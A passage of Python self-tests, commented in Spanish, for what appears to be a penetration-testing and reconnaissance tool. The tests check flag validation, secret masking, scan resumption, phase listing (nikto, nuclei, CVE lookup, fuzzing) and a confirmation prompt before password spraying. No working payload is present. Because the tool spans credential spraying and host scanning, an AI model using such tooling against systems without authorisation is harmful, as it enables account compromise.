        # A3: una credencial que no se probaría es un error, no un silencio
        for _bad in (["-p", "x"], ["-H", "aad3b435b51404eeaad3b435b51404ee"], ["--spray", ""], ["--spray", ","]):
            _code, _seen, _txt = _run_main(["10.10.10.5"] + _bad + _o)
            assert _code == 2 and not _seen, (_bad, _code, _txt[-200:])
        # A7/A8: flags que se pisan o no hacen nada → aviso
        for _argv, _word in ((["-u", "bob", "-U", __file__], "-u se ignora"),
                             (["--add-hosts", "--no-add-hosts"], "--add-hosts se ignora"),
                             (["--loot", "0"], "> 0 MB"), (["--stealth", "--min-rate", "100"], "--min-rate se ignora"),
                             (["--nvd-key", "K"], "sin --cve"), (["--no-fuzz", "--fuzz-budget", "3"], "--fuzz-budget: sin efecto"),
                             (["--local-auth"], "--local-auth no hace nada"),
                             (["--no-footprint", "--nikto"], "--nikto: necesitan el footprint web"),
                             (["--default-creds", "--nuclei"], "--nuclei: necesitan")):
            _code, _seen, _txt = _run_main(["10.10.10.5"] + _argv + _o)
            assert _code == 0 and _word in _txt, (_argv, _code, _txt[-600:])
        assert "sin efecto" not in _run_main(["10.10.10.5"] + _o)[2]
        # A6: con --hide-secrets el eco del rc no enseña secretos
        _code, _seen, _txt = _run_main(["10.10.10.5", "--hide-secrets", "-u", "a"] + _o, rc=["-p", "S3creta!"])
        assert _code == 0 and "palantirrc aplicado" in _txt and "S3creta!" not in _txt, _txt[:600]
        # A4: --resume sobre un rango conserva lo ya escaneado aunque hoy no conteste al ping
        (Path(_td) / "10.0.0.2").mkdir()
        for _extra, _want in ((["--resume"], ["10.0.0.1", "10.0.0.2"]), ([], ["10.0.0.1"])):
            _code, _seen, _txt = _run_main(["10.0.0.0/29"] + _extra + _o, live={"10.0.0.1"})
            assert sorted(t for t, _ in _seen) == _want, (_extra, _seen, _txt[-300:])
    assert _mask_argv(["--pass", "s", "-ps", "--hash=abc", "--nvd-k", "K", "--spray", "W", "--pass-list", "f",
                       "--port", "80", "-P", "g"]) == \
        ["--pass", "***", "-p***", "--hash=***", "--nvd-k", "***", "--spray", "***", "--pass-list", "f",
         "--port", "80", "-P", "g"]
    # A9: «Fases activas» dice lo que de verdad corre
    _a9 = _build_argparser().parse_args(["h", "--nikto", "--cve", "--spray", "x"])
    _ph9 = _active_phases(_a9, False, False, False)
    assert {"nikto", "cve-nvd", "password-spraying", "fuzz NO disponible (falta ffuf)"} <= set(_ph9), _ph9
    assert "fuzz-web/vhost" not in _ph9 and "udp" not in _ph9
    _ph9 = _active_phases(_build_argparser().parse_args(["h", "--no-footprint", "--nikto"]), True, True, True)
    assert "nikto" not in _ph9 and {"fuzz-web/vhost", "udp", "credenciales-aportadas"} <= set(_ph9), _ph9

    # A5: sin footprint web no se anuncia una Fase 5e que no hará nada
    for _extra, _want in ((["--no-footprint", "--nikto"], False), (["--nikto"], True)):
        _phs = []
        with tempfile.TemporaryDirectory() as _td:
            _run_fake(_td, argv=_extra, over={"phase": lambda *a, _p=_phs, **k: _p.append(a[0]),
                                              "footprint_web_slow": lambda *a, **k: None})
        assert any("Fase 5e" in x for x in _phs) is _want, (_extra, _phs)

    # A11: la confirmación usa los jobs EFECTIVOS (--jobs 4 con un solo objetivo sí pregunta)
    _asked = []

    def _no_answer(prompt):
        _asked.append(prompt)
        return "n"
    _real_isatty11, _real_nxc11 = sys.stdin.isatty, nxc_bin
    sys.stdin.isatty = lambda: True
    globals()["input"], globals()["nxc_bin"] = _no_answer, lambda: None
    try:
        _u11 = _tmpfile("\n".join(f"u{i}" for i in range(40)))
        with _ctxn.redirect_stdout(_ion.StringIO()):
            for _targets11 in ([("10.0.0.1", "")], [("10.0.0.1", ""), ("10.0.0.2", "")]):
                _a11 = _build_argparser().parse_args(["h", "-U", _u11, "-P", _u11, "--jobs", "4"])
                confirm_creds_spray(_a11, targets=_targets11)
        os.unlink(_u11)
    finally:
        sys.stdin.isatty = _real_isatty11
        del globals()["input"]
        globals()["nxc_bin"] = _real_nxc11
    assert len(_asked) == 1, _asked

    # si hasta el guardado parcial revienta, el informe de antes no pasa por actual
    with tempfile.TemporaryDirectory() as _td:
        (Path(_td) / "findings.json").write_text("{}")
        _TLS.on_interrupt = lambda: _boom()
        with _ctxn.redirect_stdout(_ion.StringIO()), _ctxn.redirect_stderr(_ion.StringIO()):
            _save_partial(Path(_td), _file_stamp(Path(_td) / "findings.json"), "motivo-x")
        assert _TLS.on_interrupt is None
        assert json.loads((Path(_td) / "findings.json").read_text())["last_run_failed"]["reason"] == "motivo-x"

    _selftest_nucleo()
    _selftest_web()
    _selftest_servicios()
    _selftest_informe()
    _selftest_parsers()
    print("selftest OK")
